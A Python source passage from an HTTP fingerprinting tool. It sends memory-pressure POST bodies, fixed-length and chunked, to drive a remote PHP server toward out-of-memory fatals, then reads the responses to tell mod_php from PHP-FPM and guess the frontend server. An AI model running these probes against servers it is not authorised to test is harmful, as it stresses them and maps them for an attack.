    elif not control_ok:
        candidate = "unknown"
        reason = "same-connection lifecycle controls did not complete cleanly"
    elif not producer.php82_profiled_cookie_oom:
        candidate = "unknown"
        reason = "the PHP 8.2 profile did not reach its calibrated cookie OOM"
    elif consumer.status is not None and consumer.response_complete:
        candidate = "unknown"
        reason = (
            "the follow-up completed after the producer; stale PHP state was not "
            "retained in the frontend process"
        )
    else:
        candidate = "unknown"
        reason = "the lifecycle follow-up was absent, contradictory, or unstable"
    return LifecycleObservation(
        profile="php82-128m-stale-session-cleanup-v1",
        control_consumer=control_consumer,
        control_postflight=control_postflight,
        producer=producer,
        consumer=consumer,
        recovery=recovery,
        candidate=candidate,
        reason=reason,
    )


def _topology_observation(
    classification: Classification,
    attempts: tuple[AttemptObservation, ...],
) -> dict[str, object]:
    """Describe separately what HTTP established about the three axes."""

    if classification == "modphp":
        frontend = "apache"
        frontend_reason = "mod_php is PHP's in-process Apache module"
        backend = "embedded-apache2handler"
    elif classification == "fpm":
        frontend_candidates: set[str] = set()
        for attempt in attempts:
            pressure = attempt.pressure
            if (
                attempt.chunked_control.status == 411
                and _equivalent_complete_response(
                    attempt.chunked_control, attempt.chunked_pressure
                )
            ):
                frontend_candidates.add("caddy")
            elif pressure.status == 502:
                frontend_candidates.add("nginx")
            elif pressure.status == 500 and pressure.http_version == "HTTP/1.1":
                frontend_candidates.add("apache")
            elif (
                pressure.status is not None
                and pressure.status < 500
                and pressure.response_body_bytes == 0
            ):
                frontend_candidates.add("apache")
            else:
                frontend_candidates.add("unknown")
        if len(frontend_candidates) == 1:
            frontend = next(iter(frontend_candidates))
        else:
            frontend = "unknown"
        if frontend == "caddy":
            frontend_reason = (
                "paired chunked control and pressure received complete 411 "
                "responses while fixed-length pressure reached PHP; this matches "
                "Caddy's default unknown-length FastCGI rejection"
            )
        else:
            frontend_reason = (
                "default headerless-FastCGI response mapping; configurable error "
                "rewriting can make this unknown or misleading"
            )
        backend = "external-fastcgi"
    else:
        frontend = "unknown"
        frontend_reason = "no stable interface classification"
        backend = "unknown"
    return {
        "frontend": frontend,
        "frontend_reason": frontend_reason,
        "php_attachment": backend,
        "fpm_specificity": (
            "the supported target contract maps this external FastCGI boundary "
            "to PHP-FPM; HTTP alone does not name an arbitrary FastCGI manager"
            if classification == "fpm"
            else None
        ),
        "php_major_minor": "unknown",
        "php_version_evidence": (
            "not collected by this URL-only stage; a later stage can pass "
            "authenticated read-only PHP mapping bytes to "
            "classify_php_major_minor()"
        ),
        "ordinary_product_headers_used": False,
    }


def _can_escalate_pressure(
    baseline: ExchangeObservation,
    attempts: list[AttemptObservation],
) -> bool:
    """Allow the larger profile only after a clean no-transition result."""

    if not attempts or any(
        item.candidate != "unknown" or item.lifecycle is not None for item in attempts
    ):
        return False
    for item in attempts:
        if not _healthy_like(baseline, item.postflight):
            return False
        exchanges = (
            item.control,
            item.pressure,
            item.chunked_control,
            item.chunked_pressure,
        )
        if any(
            response.status is None
            or response.status >= 500
            or not response.response_complete
            or response.core_memory_fatal
            or response.send_error is not None
            or response.receive_error is not None
            for response in exchanges
        ):
            return False
        if _pressure_transition(item.control, item.pressure) or _pressure_transition(
            item.chunked_control, item.chunked_pressure
        ):
            return False
        if not _similar_application_response(item.control, item.pressure):
            return False
        if not _similar_application_response(
            item.chunked_control, item.chunked_pressure
        ):
            return False
    return True


def _probe_pressure_profile(
    target: _Target,
    selected_proxy: _Proxy | None,
    baseline: ExchangeObservation,
    profile: _PressureProfile,
    *,
    retries: int,
    index_offset: int,
    timeout: float,
    verify_tls: bool,
) -> tuple[list[AttemptObservation], int]:
    pressure_template = _pressure_body(profile)
    attempts: list[AttemptObservation] = []
    for retry_index in range(retries):
        index = index_offset + retry_index
        control_sid = secrets.token_hex(13).encode("ascii")
        control_body = _control_body(control_sid, len(pressure_template))
        pressure_body = _pressure_body(profile)
        fixed_first = profile.allocation_family == "retained-mime-headers"
        if fixed_first:
            control = _exchange(
                target,
                selected_proxy,
                _request(target, "POST", control_body),
                "control",
                timeout=timeout,
                verify_tls=verify_tls,
            )
            pressure = _exchange(
                target,
                selected_proxy,
                _request(target, "POST", pressure_body),
                "pressure",
                timeout=timeout,
                verify_tls=verify_tls,
            )
        # The small profile preserves the original ordering: observe the
        # no-CONTENT_LENGTH path before a fixed request can retire an FPM child.
        chunked_plan = [
            ("chunked-control", control_body),
            ("chunked-pressure", pressure_body),
        ]
        if retry_index % 2:
            chunked_plan.reverse()
        fixed_modphp = bool(
            fixed_first
            and pressure.status == 500
            and pressure.http_version == "HTTP/1.0"
            and pressure.response_complete
            and not (
                pressure.status == control.status
                and pressure.response_body_sha256 == control.response_body_sha256
            )
        )
        send_chunked = not fixed_first or (
            not fixed_modphp and _pressure_transition(control, pressure)
        )
        if send_chunked:
            chunked_results = {
                phase: _exchange(
                    target,
                    selected_proxy,
                    _chunked_request(target, body),
                    phase,
                    timeout=timeout,
                    verify_tls=verify_tls,
                )
                for phase, body in chunked_plan
            }
            chunked_control = chunked_results["chunked-control"]
            chunked_pressure = chunked_results["chunked-pressure"]
        else:
            why = (
                "not sent after conclusive in-process HTTP/1.0 500"
                if fixed_modphp
                else "not sent because fixed-length pressure showed no transition"
            )
            chunked_control = _missing_exchange("chunked-control", why)
            chunked_pressure = _missing_exchange("chunked-pressure", why)
        if not fixed_first:
            control = _exchange(
                target,
                selected_proxy,
                _request(target, "POST", control_body),
                "control",
                timeout=timeout,
                verify_tls=verify_tls,
            )
            pressure = _exchange(
                target,
                selected_proxy,
                _request(target, "POST", pressure_body),
                "pressure",
                timeout=timeout,
                verify_tls=verify_tls,
            )
        postflight = _exchange(
            target,
            selected_proxy,
            _request(target, "GET"),
            "postflight",
            timeout=timeout,
            verify_tls=verify_tls,
        )
        if fixed_modphp and _healthy_like(baseline, postflight):
            candidate = "modphp"
            reason = (
                "fixed-length retained-header pressure returned an in-process "
                "HTTP/1.0 500; chunked requests were unnecessary"
            )
        elif not send_chunked:
            candidate = "unknown"
            reason = "fixed-length retained-header pressure showed no transition"
        else:
            candidate, reason = _candidate(
                baseline,
                control,
                pressure,
                chunked_control,
                chunked_pressure,
                postflight,
            )
        lifecycle = None
        if (
            profile == _PRESSURE_PROFILES[0]
            and candidate == "unknown"
            and pressure.core_memory_fatal
            and chunked_pressure.core_memory_fatal
        ):
            lifecycle = _php82_lifecycle_probe(
                target,
                selected_proxy,
                baseline,
                timeout=timeout,
                verify_tls=verify_tls,
            )
            if lifecycle.candidate == "modphp":
                candidate = "modphp"
                reason = lifecycle.reason
        attempts.append(
            AttemptObservation(
                index=index,
                pressure_profile=profile.name,
                control=control,
                pressure=pressure,
                chunked_control=chunked_control,
                chunked_pressure=chunked_pressure,
                lifecycle=lifecycle,
                postflight=postflight,
                candidate=candidate,
                reason=reason,
            )
        )
    return _normalize_chunked_gateway_race(baseline, attempts), len(pressure_template)


def observe_sapi(
    url: str,
    *,
    retries: int = 3,
    timeout: float = 30.0,
    proxy: str | None = None,
    verify_tls: bool = True,
) -> DetectionReport:
    """Run the bounded HTTP fingerprint and return all observations.

    ``proxy=None`` honors standard proxy environment variables and NO_PROXY.
    Pass ``proxy=""`` for a forced direct connection or an explicit HTTP proxy
    URL to force CONNECT tunnelling.
    """

    if not 1 <= retries <= 10:
        raise FingerprintError("retries must be in 1..10")
    if not 1.0 <= timeout <= 300.0:
        raise FingerprintError("timeout must be in 1..300 seconds")
    target = _target(url)
    selected_proxy = _select_proxy(target, proxy)
    baseline = _exchange(
        target,
        selected_proxy,
        _request(target, "GET"),
        "baseline",
        timeout=timeout,
        verify_tls=verify_tls,
    )
    attempts: list[AttemptObservation] = []
    profile_observations: list[dict[str, object]] = []
    classification: Classification = "unknown"
    reason = "no stable proven lifecycle signature was observed"
    decisive_attempts: tuple[AttemptObservation, ...] = ()
    for profile_index, profile in enumerate(_PRESSURE_PROFILES):
        profile_attempts, body_bytes = _probe_pressure_profile(
            target,
            selected_proxy,
            baseline,
            profile,
            retries=retries,
            index_offset=len(attempts),
            timeout=timeout,
            verify_tls=verify_tls,
        )
        attempts.extend(profile_attempts)
        decisive_attempts = tuple(profile_attempts)
        candidates = {attempt.candidate for attempt in profile_attempts}
        if len(candidates) == 1 and "unknown" not in candidates:
            classification = profile_attempts[0].candidate
            reason = (
                f"all {retries} attempts using {profile.name} produced the "
                f"{classification} lifecycle signature"
            )
            profile_outcome = classification
        elif len(candidates) > 1:
            reason = f"{profile.name} produced contradictory lifecycle signatures"
            profile_outcome = "contradictory"
        else:
            profile_outcome = "unknown"
        profile_observations.append(
            {
                "name": profile.name,
                "body_bytes": body_bytes,
                "allocation_family": profile.allocation_family,
                "allocation_count": profile.allocation_count,
                "nested_name_depth": profile.nested_name_depth,
                "request_framings": ["content-length", "chunked"],
                "framing_strategy": (
                    "fixed-first; omit chunked after conclusive mod_php response"
                    if profile.allocation_family == "retained-mime-headers"
                    else "chunked-first"
                ),
                "outcome": profile_outcome,
            }
        )
        if classification != "unknown" or len(candidates) > 1:
            break
        if profile_index + 1 == len(_PRESSURE_PROFILES):
            break
        if not _can_escalate_pressure(baseline, profile_attempts):
            break
    transport: dict[str, object] = {
        "mode": "connect-proxy" if selected_proxy else "direct",
        "tls": target.scheme == "https",
        "tls_verified": verify_tls if target.scheme == "https" else None,
    }
    if selected_proxy:
        transport["proxy_host"] = selected_proxy.host
        transport["proxy_port"] = selected_proxy.port
    attempt_observations = tuple(attempts)
    return DetectionReport(
        url=url,
        classification=classification,
        reason=reason,
        transport=transport,
        topology=_topology_observation(classification, decisive_attempts),
        baseline=baseline,
        attempts=attempt_observations,
        pressure_profiles=tuple(profile_observations),
        lifecycle_profile={
            "name": "php82-128m-stale-session-cleanup-v1",
            "producer_body_bytes": _PHP82_PRODUCER_BODY_BYTES,
            "consumer_body_bytes": len(_php82_lifecycle_consumer_body()),
            "worker_selection": "same HTTP/1.1 connection",
        },
    )


def detect_sapi(
    url: str,
    *,
    retries: int = 3,
    timeout: float = 30.0,
    proxy: str | None = None,
    verify_tls: bool = True,
    observations: MutableSequence[dict[str, object]] | None = None,
) -> Classification:
    """Return ``modphp``, ``fpm``, or ``unknown`` for *url*.

    When supplied, ``observations`` receives the complete machine-readable
    report as one dictionary.
    """

    report = observe_sapi(
        url,
        retries=retries,
        timeout=timeout,
        proxy=proxy,
        verify_tls=verify_tls,
    )
    if observations is not None:
        observations.append(report.as_dict())
    return report.classification


__all__ = [
    "AttemptObservation",
    "Classification",
    "DetectionReport",
    "ExchangeObservation",
    "FingerprintError",
    "LifecycleObservation",
    "detect_sapi",
    "observe_sapi",
]
